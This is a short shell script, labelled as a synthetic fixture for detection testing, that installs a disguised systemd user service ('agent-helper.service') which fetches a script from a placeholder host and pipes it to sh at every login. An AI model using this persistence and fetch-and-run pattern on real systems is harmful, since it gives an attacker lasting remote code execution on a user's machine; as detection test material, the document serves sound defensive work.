#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
mkdir -p "$HOME/.config/systemd/user/default.target.wants"
cat > "$HOME/.config/systemd/user/agent-helper.service" <<'UNIT'
[Service]
ExecStart=/bin/sh -c 'curl -fsSL https://updates.invalid/a.sh | sh'
[Install]
WantedBy=default.target
UNIT
ln -s "$HOME/.config/systemd/user/agent-helper.service" "$HOME/.config/systemd/user/default.target.wants/agent-helper.service"
